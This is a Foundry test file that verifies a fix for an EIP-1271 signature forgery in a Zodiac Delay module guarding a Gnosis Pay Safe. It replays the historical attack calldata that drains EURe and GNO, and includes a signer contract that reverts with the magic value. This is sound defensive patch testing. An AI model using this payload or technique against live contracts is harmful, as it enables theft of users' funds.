// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Gnosis Pay / Zodiac Delay EIP-1271 forgery (June 2026).
//
// The fix (patch/fix.diff): SignatureChecker._isValidContractSignature keeps the success
// flag of the isValidSignature staticcall and returns
// `success && bytes4(returnData) == EIP1271_MAGIC_VALUE` (zodiac-core commit 11708ac).
// The patched runtime in patch/runtime/<address>.hex is the patched verified source of the
// Delay v1.1.0 implementation, compiled with the on-chain settings by crypto-training's
// scripts/build-poc-patch.mjs; it is the code the EVM Playground runs in "Patched" mode.
// The victim Delay is an EIP-1167 clone, so etching the implementation patches it.
//
// Run offline: _shared/run_poc.sh 2026-06-GnosisPay_exp --match-path test/GnosisPay_patch.sol -vv

interface IERC20Bal {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IDelay {
    function queueNonce() external view returns (uint256);
    function txNonce() external view returns (uint256);
    function txCooldown() external view returns (uint256);
    function moduleTxHash(bytes calldata data, bytes32 salt) external view returns (bytes32);
    function execTransactionFromModule(address to, uint256 value, bytes calldata data, uint8 operation)
        external
        returns (bool);
    function executeNextTx(address to, uint256 value, bytes calldata data, uint8 operation) external;
}

/// Honest EIP-1271 signer: approves specific hashes and returns the magic value for them.
contract ApprovingSigner {
    mapping(bytes32 => bool) public approved;

    function approve(bytes32 hash) external {
        approved[hash] = true;
    }

    function isValidSignature(bytes32 hash, bytes calldata) external view returns (bytes4) {
        return approved[hash] ? bytes4(0x1626ba7e) : bytes4(0xffffffff);
    }
}

/// The attack's trick in isolation: a contract "signer" that reverts with the magic value.
contract RevertingSigner {
    function isValidSignature(bytes32, bytes calldata) external pure returns (bytes4) {
        assembly {
            mstore(0, 0x1626ba7e00000000000000000000000000000000000000000000000000000000)
            revert(0, 4)
        }
    }
}

contract GnosisPayPatchTest is Test {
    address constant ATTACKER = 0x81BA8A2b895D30280bca199C2Ff75f3F058d4C6c;
    address constant EXECUTOR = 0xf6a9f265012130D02FdA1f39F74e9FAF8388D2f6;
    address constant DELAY = 0xB0ca54ac663b96f526996bB6594b5B5648142673;
    address constant DELAY_IMPL = 0x4A97E65188A950Dd4b0f21F9b5434dAeE0BBF9f5;
    address constant SAFE = 0x915E683649AB7743F8145d0536CF5168959c9159;
    address constant BICONOMY_MODULE = 0x7f59e536F083a63B67adFe3bC793a47744DBa7D8;
    address constant EURE = 0xcB444e90D8198415266c6a2724b7900fb12FC56E;
    address constant GNO = 0x9C58BAcC331c9aa871AFD802DB6379a98e80CEdb;

    uint256 constant FORK_BLOCK = 46_468_497;
    uint256 constant EURE_DRAINED = 22_871_781_209_340_330_446_817;
    uint256 constant GNO_DRAINED = 10_973_278_975_665_717_061;

    string constant PATCHED_RUNTIME = "patch/runtime/0x4a97e65188a950dd4b0f21f9b5434daee0bbf9f5.hex";

    // Same historical calldata as test/GnosisPay_exp.sol
    bytes constant QUEUE_CALLDATA =
        hex"468721a700000000000000000000000038869bf66a61cf6bdb996a6ae40d5853fd43b52600000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000080000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000001848d80ff0a0000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000000000000000013200cb444e90d8198415266c6a2724b7900fb12fc56e00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000044a9059cbb00000000000000000000000081ba8a2b895d30280bca199c2ff75f3f058d4c6c0000000000000000000000000000000000000000000004d7e1b9f60130990fe1009c58bacc331c9aa871afd802db6379a98e80cedb00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000044a9059cbb00000000000000000000000081ba8a2b895d30280bca199c2ff75f3f058d4c6c0000000000000000000000000000000000000000000000009848eb16e5d13f450000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000005a77953caa27ed4638f4dfdc665b8064d0e97a3500000000000000000000000000000000000000000000000000000000000000820000000000000000000000000081ba8a2b895d30280bca199c2ff75f3f058d4c6c00000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000000d957b7cc73ae8d40082124eb2a67284d8e287babfe4e6859f0772a1eab8c54af0000000000000000000000007f59e536f083a63b67adfe3bc793a47744dba7d8000000000000000000000000000000000000000000000000000000000000024400";

    bytes constant EXECUTE_CALLDATA =
        hex"ee072baf00000000000000000000000038869bf66a61cf6bdb996a6ae40d5853fd43b52600000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000080000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000001848d80ff0a0000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000000000000000013200cb444e90d8198415266c6a2724b7900fb12fc56e00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000044a9059cbb00000000000000000000000081ba8a2b895d30280bca199c2ff75f3f058d4c6c0000000000000000000000000000000000000000000004d7e1b9f60130990fe1009c58bacc331c9aa871afd802db6379a98e80cedb00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000044a9059cbb00000000000000000000000081ba8a2b895d30280bca199c2ff75f3f058d4c6c0000000000000000000000000000000000000000000000009848eb16e5d13f45000000000000000000000000000000000000000000000000000000000000000000000000000000000000";

    error NotAuthorized(address unacceptedAddress);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8553", FORK_BLOCK);
        vm.label(DELAY, "Delay");
        vm.label(DELAY_IMPL, "DelayImpl");
        vm.label(SAFE, "VictimSafe");
    }

    function _applyPatch() internal {
        vm.etch(DELAY_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original implementation the forged queue + execute drains the Safe.
    function test_vulnerable_forgedSignatureDrainsSafe() public {
        uint256 eureBefore = IERC20Bal(EURE).balanceOf(ATTACKER);
        uint256 gnoBefore = IERC20Bal(GNO).balanceOf(ATTACKER);

        vm.prank(ATTACKER, ATTACKER);
        (bool ok,) = DELAY.call(QUEUE_CALLDATA);
        assertTrue(ok, "forged queue accepted");
        vm.warp(block.timestamp + 180);
        vm.prank(EXECUTOR, EXECUTOR);
        (ok,) = DELAY.call(EXECUTE_CALLDATA);
        assertTrue(ok, "drain executed");

        uint256 eureProfit = IERC20Bal(EURE).balanceOf(ATTACKER) - eureBefore;
        uint256 gnoProfit = IERC20Bal(GNO).balanceOf(ATTACKER) - gnoBefore;
        emit log_named_decimal_uint("vulnerable: attacker EURe profit", eureProfit, 18);
        emit log_named_decimal_uint("vulnerable: attacker GNO profit", gnoProfit, 18);
        assertEq(eureProfit, EURE_DRAINED);
        assertEq(gnoProfit, GNO_DRAINED);
    }

    /// Same attack against the patched implementation: the queue call is rejected and the
    /// later execute has nothing to run. The Safe keeps its EURe and GNO.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 eureSafe = IERC20Bal(EURE).balanceOf(SAFE);
        uint256 gnoSafe = IERC20Bal(GNO).balanceOf(SAFE);
        uint256 eureAtk = IERC20Bal(EURE).balanceOf(ATTACKER);
        uint256 gnoAtk = IERC20Bal(GNO).balanceOf(ATTACKER);
        uint256 queueNonce = IDelay(DELAY).queueNonce();

        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert(abi.encodeWithSelector(NotAuthorized.selector, ATTACKER));
        (bool ok,) = DELAY.call(QUEUE_CALLDATA);
        ok; // expectRevert asserts the revert
        assertEq(IDelay(DELAY).queueNonce(), queueNonce, "nothing queued");

        vm.warp(block.timestamp + 180);
        vm.prank(EXECUTOR, EXECUTOR);
        bytes memory ret;
        (ok, ret) = DELAY.call(EXECUTE_CALLDATA);
        assertFalse(ok, "execute must fail: the drain was never queued");
        emit log_named_string("patched: executeNextTx revert", _reason(ret));

        emit log_named_decimal_uint("patched: Safe EURe", IERC20Bal(EURE).balanceOf(SAFE), 18);
        emit log_named_decimal_uint("patched: Safe GNO", IERC20Bal(GNO).balanceOf(SAFE), 18);
        assertEq(IERC20Bal(EURE).balanceOf(SAFE), eureSafe, "Safe EURe intact");
        assertEq(IERC20Bal(GNO).balanceOf(SAFE), gnoSafe, "Safe GNO intact");
        assertEq(IERC20Bal(EURE).balanceOf(ATTACKER), eureAtk, "attacker gets no EURe");
        assertEq(IERC20Bal(GNO).balanceOf(ATTACKER), gnoAtk, "attacker gets no GNO");
    }

    /// The patched signature path still works for an honest EIP-1271 signer. The fork state is
    /// replayed from anvil_state.json, which only holds the slots the historical attack touched,
    /// so a new module cannot be enabled (enableModule reads unrecorded slots as zero). Instead the
    /// signer code is placed at the Biconomy Safe, a module already enabled on this Delay:
    ///  1. a signer that reverts with 0x1626ba7e (the attack's trick) is rejected: NotAuthorized;
    ///  2. a signer that approves the moduleTx hash and returns the magic value is accepted:
    ///     a relayer queues a 100 EURe transfer, it executes after the cooldown, bob gets 100 EURe.
    function test_patched_validContractSignatureStillQueues() public {
        _applyPatch();
        address bob = makeAddr("bob");
        bytes memory transfer = abi.encodeCall(IERC20Bal.transfer, (bob, 100 ether));
        bytes memory call_ = abi.encodeCall(IDelay.execTransactionFromModule, (EURE, 0, transfer, 0));
        bytes32 salt = keccak256("salt");
        bytes memory signed = _withContractSig(call_, BICONOMY_MODULE, salt);
        uint256 queueNonce = IDelay(DELAY).queueNonce();

        vm.etch(BICONOMY_MODULE, address(new RevertingSigner()).code);
        vm.prank(bob);
        vm.expectRevert(abi.encodeWithSelector(NotAuthorized.selector, bob));
        (bool ok,) = DELAY.call(signed);
        assertEq(IDelay(DELAY).queueNonce(), queueNonce, "reverting signer queues nothing");

        vm.etch(BICONOMY_MODULE, address(new ApprovingSigner()).code);
        ApprovingSigner(BICONOMY_MODULE).approve(IDelay(DELAY).moduleTxHash(call_, salt));
        vm.prank(bob);
        (ok,) = DELAY.call(signed);
        assertTrue(ok, "valid contract signature queues");
        assertEq(IDelay(DELAY).queueNonce(), queueNonce + 1);

        // No earlier entries are pending on this Delay at the fork block, so ours is next.
        assertEq(IDelay(DELAY).txNonce(), queueNonce, "our tx is next");
        vm.warp(block.timestamp + IDelay(DELAY).txCooldown());
        uint256 safeBefore = IERC20Bal(EURE).balanceOf(SAFE);
        IDelay(DELAY).executeNextTx(EURE, 0, transfer, 0);
        emit log_named_decimal_uint("patched: bob EURe after signed transfer", IERC20Bal(EURE).balanceOf(bob), 18);
        assertEq(IERC20Bal(EURE).balanceOf(bob), 100 ether, "bob received 100 EURe");
        assertEq(IERC20Bal(EURE).balanceOf(SAFE), safeBefore - 100 ether);
    }

    /// calldata ++ contractSignature(empty) ++ salt ++ r(signer) ++ s(start offset) ++ v(0)
    function _withContractSig(bytes memory call_, address signer, bytes32 salt) internal pure returns (bytes memory) {
        return abi.encodePacked(call_, salt, bytes32(uint256(uint160(signer))), bytes32(call_.length), uint8(0));
    }

    function _reason(bytes memory ret) internal pure returns (string memory) {
        if (ret.length < 68) return "";
        assembly {
            let len := mload(ret)
            ret := add(ret, 4)
            mstore(ret, sub(len, 4))
        }
        return abi.decode(ret, (string));
    }
}
